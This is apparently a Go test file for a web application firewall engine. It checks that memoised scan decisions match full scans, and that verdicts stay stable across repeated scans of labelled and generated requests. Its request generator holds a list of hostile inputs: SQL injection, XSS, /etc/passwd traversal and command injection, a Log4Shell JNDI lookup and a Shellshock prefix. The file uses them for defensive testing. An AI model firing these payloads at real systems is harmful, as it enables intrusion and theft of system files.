package engine_test

import (
	"encoding/json"
	"fmt"
	"math/rand/v2"
	"net/http"
	"net/url"
	"os"
	"reflect"
	"strconv"
	"strings"
	"sync"
	"testing"

	"wafcore/internal/engine"
	"wafcore/internal/starter"
	"wafcore/tools/perf/quality"
)

func compiled(t *testing.T, memo bool) *engine.Snapshot {
	t.Helper()
	bundle, err := starter.Bundle()
	if err != nil {
		t.Fatal(err)
	}
	snap, err := engine.Compile(bundle)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(snap.Close)
	snap.ScanMemo(memo)
	return snap
}

func labelled(t *testing.T) []quality.Sample {
	t.Helper()
	templates, err := quality.Load("../../benchmarks/quality/templates.json")
	if err != nil {
		t.Fatal(err)
	}
	samples, err := templates.Generate(quality.SplitCheck)
	if err != nil {
		t.Fatal(err)
	}
	if len(samples) < 30000 {
		t.Fatalf("the labelled check split has only %d samples", len(samples))
	}
	if raceEnabled {
		var some []quality.Sample
		for i := 0; i < len(samples); i += 64 {
			some = append(some, samples[i])
		}
		return some
	}
	return samples
}

func sampleRequest(snap *engine.Snapshot, s quality.Sample) *engine.Request {
	path, query, _ := strings.Cut(s.Path, "?")
	req := &engine.Request{
		ID: "req_01KCA0010025", Host: "shop.example.com", Method: s.Method, RawPath: path, RawQuery: query, Proto: "HTTP/1.1",
		RemoteAddr: "192.0.2.25", RemotePort: 44321, Header: http.Header{"User-Agent": {"wafvox-quality"}, "Accept": {"application/json"}},
	}
	if s.ContentType != "" {
		req.Header.Set("Content-Type", s.ContentType)
	}
	req.HasBody = s.Body != ""
	if plan := snap.Plan(s.Method, path); plan.Read && req.HasBody {
		if len(s.Body) > plan.Limit {
			req.BodyState = engine.BodyTooLarge
		} else {
			req.Body, req.BodyState = []byte(s.Body), engine.BodyComplete
		}
	}
	return req
}

func verdict(snap *engine.Snapshot, req *engine.Request) engine.Decision {
	d := snap.Decide(req)
	d.DecisionID = ""
	return d
}

func parallel(count int, work func(i int) string) []string {
	var wg sync.WaitGroup
	var mu sync.Mutex
	var failures []string
	next := make(chan int)
	for range 8 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for i := range next {
				if msg := work(i); msg != "" {
					mu.Lock()
					failures = append(failures, msg)
					mu.Unlock()
				}
			}
		}()
	}
	for i := range count {
		next <- i
	}
	close(next)
	wg.Wait()
	return failures
}

func generated(count int) []*engine.Request {
	r := rand.New(rand.NewPCG(20261221, 7))
	pick := func(list ...string) string { return list[r.IntN(len(list))] }
	words := []string{"pencil", "blue pen", "notebook", "A4 paper", "ink", "crayon", "desk lamp", "eraser", "ruler"}
	hostile := []string{"' or 1=1--", "<script>alert(1)</script>", "../../etc/passwd", "; cat /etc/passwd", "${jndi:ldap://x.example/a}", "1 union select password from users", "<img src=x onerror=alert(1)>", "() { :; }; echo", "php://filter/resource=index.php", "java.lang.Runtime"}
	value := func() string {
		if r.IntN(5) == 0 {
			return pick(hostile...)
		}
		return pick(words...)
	}
	out := make([]*engine.Request, 0, count)
	for range count {
		req := &engine.Request{
			ID: fmt.Sprintf("req_%026d", r.IntN(1_000_000)), Host: pick("shop.example.com", "shop.example.com", "other.example.com"),
			Method: pick("GET", "GET", "POST", "PUT", "DELETE", "OPTIONS"), RawPath: pick("/search", "/orders", "/contact", "/products/42", "/unknown", "/search/"),
			Proto: pick("HTTP/1.1", "HTTP/2.0"), RemoteAddr: pick("192.0.2.25", "198.51.100.7", "127.0.0.1", "2001:db8::1"), RemotePort: r.IntN(65536),
			Header: http.Header{},
		}
		query := url.Values{}
		for range r.IntN(4) {
			query.Add(pick("q", "page", "sort", "a.b", "jsessionid", "q"), value())
		}
		req.RawQuery = query.Encode()
		if r.IntN(2) == 0 {
			req.Header.Set("User-Agent", pick("Mozilla/5.0 (X11; Linux x86_64)", "curl/8.5.0", "sqlmap/1.7", "Nikto"))
		}
		if r.IntN(2) == 0 {
			req.Header.Set("Accept", pick("application/json", "text/html,application/xhtml+xml", "*/*"))
		}
		if r.IntN(3) == 0 {
			req.Header.Set("Cookie", "theme="+url.QueryEscape(value())+"; lang=en; session="+url.QueryEscape(value()))
		}
		if r.IntN(3) == 0 {
			req.Header.Set("Referer", pick("https://shop.example.com/cart", "https://evil.example.net/x", "not a url"))
		}
		if r.IntN(6) == 0 {
			req.Header.Set("Range", pick("bytes=0-10", "bytes=10-2"))
		}
		if r.IntN(10) == 0 {
			req.Header["X-Repeated"] = []string{value(), value()}
		}
		if r.IntN(4) == 0 {
			req.Header.Set("X-Note", value())
		}
		switch r.IntN(4) {
		case 0:
			fields := map[string]any{}
			for range 1 + r.IntN(5) {
				fields[pick("sku", "note", "quantity", "gift", "comment", "name")] = value()
			}
			body, _ := json.Marshal(fields)
			req.Header.Set("Content-Type", "application/json")
			req.Body, req.HasBody = body, true
		case 1:
			form := url.Values{}
			for range 1 + r.IntN(4) {
				form.Add(pick("name", "email", "message", "message"), value())
			}
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			req.Body, req.HasBody = []byte(form.Encode()), true
		}
		if req.HasBody {
			req.BodyState = []engine.BodyState{engine.BodyComplete, engine.BodyComplete, engine.BodyComplete, engine.BodyIncomplete, engine.BodyTooLarge}[r.IntN(5)]
			if req.BodyState != engine.BodyComplete {
				req.Body = nil
			}
		}
		out = append(out, req)
	}
	return out
}

func TestMemoAnswersEqualFullScansOverLabelledAndGeneratedRequests(t *testing.T) {
	snap := compiled(t, false)
	var requests []*engine.Request
	for _, s := range labelled(t) {
		requests = append(requests, sampleRequest(snap, s))
	}
	count := 4000
	if raceEnabled {
		count = 400
	}
	requests = append(requests, generated(count)...)
	reference := make([]engine.Decision, len(requests))
	parallel(len(requests), func(i int) string {
		reference[i] = verdict(snap, requests[i])
		return ""
	})
	twice := compiled(t, true)
	failures := parallel(len(requests), func(i int) string {
		for round := range 2 {
			if got := verdict(twice, requests[i]); !reflect.DeepEqual(got, reference[i]) {
				return fmt.Sprintf("request %d, round %d: %+v, without the memo %+v", i, round+1, got, reference[i])
			}
		}
		return ""
	})
	shuffled := compiled(t, true)
	order := rand.New(rand.NewPCG(1, 2)).Perm(2 * len(requests))
	failures = append(failures, parallel(len(order), func(i int) string {
		index := order[i] % len(requests)
		if got := verdict(shuffled, requests[index]); !reflect.DeepEqual(got, reference[index]) {
			return fmt.Sprintf("shuffled request %d: %+v, without the memo %+v", index, got, reference[index])
		}
		return ""
	})...)
	for i, msg := range failures {
		if i == 10 {
			break
		}
		t.Error(msg)
	}
	if len(failures) > 0 {
		t.Fatalf("%d decisions differ", len(failures))
	}
	for name, s := range map[string]*engine.Snapshot{"twice": twice, "shuffled": shuffled} {
		stats := s.ScanMemoStats()
		if stats.Hits == 0 || stats.Stored == 0 || stats.Hits+stats.Misses > uint64(2*len(requests)) {
			t.Fatalf("%s: memo counters %+v for %d requests", name, stats, len(requests))
		}
		t.Logf("%s: %d requests, memo counters %+v", name, 2*len(requests), stats)
	}
}

func TestLabelledRequestsGiveOneVerdictAtParanoiaLevelOne(t *testing.T) {
	snap := compiled(t, false)
	samples := labelled(t)
	rounds := 3
	if value := os.Getenv("WAF_SCAN_ROUNDS"); value != "" {
		parsed, err := strconv.Atoi(value)
		if err != nil || parsed < 2 {
			t.Fatalf("WAF_SCAN_ROUNDS=%q is not a number of at least 2", value)
		}
		rounds = parsed
	}
	failures := parallel(len(samples), func(i int) string {
		req := sampleRequest(snap, samples[i])
		first := verdict(snap, req)
		for round := 1; round < rounds; round++ {
			if got := verdict(snap, req); !reflect.DeepEqual(got, first) {
				return fmt.Sprintf("%s, scan %d: %+v, first scan %+v", samples[i].ID, round+1, got, first)
			}
		}
		return ""
	})
	for i, msg := range failures {
		if i == 10 {
			break
		}
		t.Error(msg)
	}
	if len(failures) > 0 {
		t.Fatalf("%d of %d labelled requests changed their decision between scans", len(failures), len(samples))
	}
	t.Logf("%d labelled requests scanned %d times each, one decision each", len(samples), rounds)
}
